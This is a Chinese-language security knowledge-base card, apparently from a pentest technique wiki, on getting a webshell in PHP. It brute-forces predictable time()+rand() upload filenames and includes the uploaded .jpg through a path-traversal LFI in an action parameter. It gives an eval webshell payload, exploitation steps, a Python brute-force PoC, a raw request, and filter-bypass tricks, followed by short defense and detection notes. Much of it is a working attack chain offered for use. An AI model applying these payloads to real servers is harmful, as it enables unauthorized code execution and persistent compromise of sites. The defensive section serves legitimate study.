---
id: web-php-file-inclusion-upload-timestamp-rand-name-brute-action-lfi
title: 上传保存名=<原名去点>+time()+rand(1,100)+.jpg 且无回显：按服务器时区爆破秒级时间戳×随机数猜出文件名，再经 views/action 路径穿越 LFI 包含 .jpg 执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: upload-timestamp-rand-name-brute-action-lfi
tags:
- php
- file-inclusion
- lfi
- file-upload
- filename-bruteforce
- timestamp
- rand
- path-traversal
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1471
  verified_at: '2026-12-21T13:08:32+08:00'
  notes: 已对照原文及关键截图核对：index.php 的 require_once 拼接 views/ 与 action、upload() 的 str_replace 去点斜杠后拼 time().rand(1,100) 加 .jpg 存入 /app/adminpic、clean_danger.sh 对 php 标签清理及 - 开头文件名与短标签绕过、-ensa15208146021.jpg 爆破与 action 路径穿越 LFI 示例均与原文一致；PoC 合理；未本机复跑；frontmatter 无 sources/source_url。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-upload-timestamp-rand-name-brute-action-lfi/
draft: false
kb_aliases:
- 上传文件名 时间戳 随机数 爆破
- time().rand(1,100) 文件名
- action 参数路径穿越 LFI
- views/action require_once 穿越
- 上传 jpg LFI 包含 getshell
- date_default_timezone_set PRC 时间戳爆破
---

## 一句话结论

后台上传把文件保存为 `<原文件名去点去斜杠> + time() + rand(1,100) + .jpg`（如 `-ensa15208146021.jpg`），上传接口不回显新文件名；单入口 `index.php` 用 `require_once 'views/'.$_GET['action']` 按 action 包含文件，可传 `action=../../../../app/adminpic/<name>.jpg` 路径穿越 LFI 包含已上传图片。攻击者按服务器时区估算上传秒级时间戳，对时间戳附近 ±数秒 × rand 1..100 构造候选文件名并发请求，命中含 PHP 代码的 .jpg 即执行拿 webshell。

## 原理

- **可预测的重命名规则**：`upload($file)` 先 `str_replace` 去掉原文件名里的 `.`、`/`、`\`，再拼 `$file_true_name . time() . rand(1,100) . '.jpg'` 存入 `/app/adminpic/`。`rand(1,100)` 只有 100 个取值，`time()` 是服务器秒级 Unix 时间戳；候选空间仅“时间窗口秒数 × 100”，远小于随机不可猜文件名。
- **LFI 入口（视图包含路径穿越）**：`index.php` 里 `if(isset($_GET['action'])) require_once 'views/'.$_GET['action'];`，action 直接拼在 `views/` 前缀后，可用 `../` 穿越到任意路径；PHP include/require 不看扩展名，图片文件里的 PHP 代码照样执行。
- **为什么需要爆破文件名**：上传成功后接口不回显（或页面不可见）新文件名，只能按规则推；原作者脚本按服务器时区（`date_default_timezone_set("PRC")`，页面响应头时间可校准本机时钟）取上传时刻 `t0`，在 `t0±数秒` 与 `r=1..100` 上遍历 URL，直到 webshell 输出出现。
- **为什么上传的 .jpg 能当 webshell**：文件除扩展名是 .jpg 外并无图片内容（或直接是 PHP 代码），内容检测/清理被绕过（`<?=` 短标签避开 `<?php` 匹配、`-` 开头文件名让 `rm *.jpg` 报错；见关联卡）。经 LFI 包含后按 PHP 解析执行。
- **原文样本**：`index.php?action=../../../../app/adminpic/-ensa15208146021.jpg`，原名 `-ensa`、time=1520814602、rand=1。

## 触发条件

- 存在可拼接 include/require 路径的用户可控参数（如 `require_once 'views/'.$_GET['action']`），可用 `../` 穿越到上传目录或其它文件。
- 上传保存名为“原文件名 + time() + rand(小范围)”且上传响应不回显文件名。
- 上传的 .jpg 可含可执行 PHP（绕过内容检测/清理），Web 服务器不解析 .jpg 但 LFI include 会执行。
- 攻击者能把服务器时钟对齐到秒级（响应 Date 头/已知时间戳）。

## 利用步骤

1. 上传含 PHP 代码的 .jpg（如 `<?=eval($_REQUEST[1])?>`），记录上传请求时刻并读取响应 `Date` 头对齐服务器时间 `t0`。
2. 遍历 `t ∈ [t0-2, t0+5]` 与 `r ∈ [1,100]`，拼候选 `name = <原名> + str(t) + str(r) + '.jpg'`。
3. 请求 `index.php?action=../../../../app/adminpic/<name>`（webshell 按约定带参），检查响应是否出现执行标记。
4. 命中即得到可用的 LFI 路径；之后直接以该 URL 当 webshell 访问。
5. 同一 LFI 前缀还能包含 session 文件（`/var/lib/php5/sess_<PHPSESSID>`）或其它 PHP 文件。

## PoC

```python
import requests

target = "http://<target>/index.php"
base   = "../../../../app/adminpic/"
orig   = "-ensa"            # 上传文件名去掉点/斜杠后的部分
t0     = 1520814602         # 上传时刻（服务器秒级时间戳，用响应 Date 头校准）

for t in range(t0 - 2, t0 + 6):
    for r in range(1, 101):
        name = f"{orig}{t}{r}.jpg"
        url = f"{target}?action={base}{name}"
        try:
            resp = requests.get(url, timeout=5)
        except requests.RequestException:
            continue
        if "PAYLOAD_MARKER" in resp.text:
            print("FOUND", url)
            raise SystemExit
print("not found")
```

原文请求示例：

```http
GET /index.php?action=../../../../app/adminpic/-ensa15208146021.jpg HTTP/1.1
Host: <target>
```

## 变体与关联

- [[web-generic-file-upload-random-filename-db-path-sqli-read]]：同类“time()+rand 文件名”，那张卡是用已获得的 SQLi 查库回读上传路径；本卡是上传接口不回显时按时间戳×随机数爆破。
- [[crypto-prng-php-mt-rand-small-seed-upload-filename-bruteforce]]：另一类文件名预测（mt_srand 小种子枚举复算随机前缀）。
- [[web-php-file-inclusion-single-entry-action-param-traversal-ueditor]]：同为 action 参数拼 include 路径穿越（另一 CMS 的单入口）。
- [[pentest-persistence-webshell-dot-dash-filename-evasion]]：`-` 开头文件名让 `rm *.jpg`/`rm -rf *` 报错（原文上传文件名用 `-ensa...` 即配合绕过 `rm *.jpg` 清理）。
- [[web-generic-file-upload-php-shorttag-assert-foreach-content-waf-bypass]]、[[web-generic-file-upload-script-language-php-longtag-content-filter-bypass]]：`<?php` 内容检测被 `<?=`/长标签绕过的同类卡。
- 变体：保存名用 `time().rand(1000,9999)`、`uniqid()` 时同理，扩大枚举空间即可；并发请求提速；先用 HEAD/小请求减少流量。

## 检测与防御

- 防御：上传保存名用密码学随机数（`random_bytes`/`bin2hex`）并足够长，不落地可预测的时间戳；上传后返回随机路径或记录到可查接口。
- 防御：包含视图时用白名单 action 映射（如 `['login'=>'views/login', ...]`），绝不把 `$_GET` 直接拼进 include/require；`open_basedir` 限制包含范围。
- 检测：同会话短时间内对 `index.php?action=..` 大量 404/200，参数含 `../`、`adminpic/`、`.jpg`；上传目录下 .jpg 被 include 访问；上传后紧跟同名不同随机后缀的密集探测。
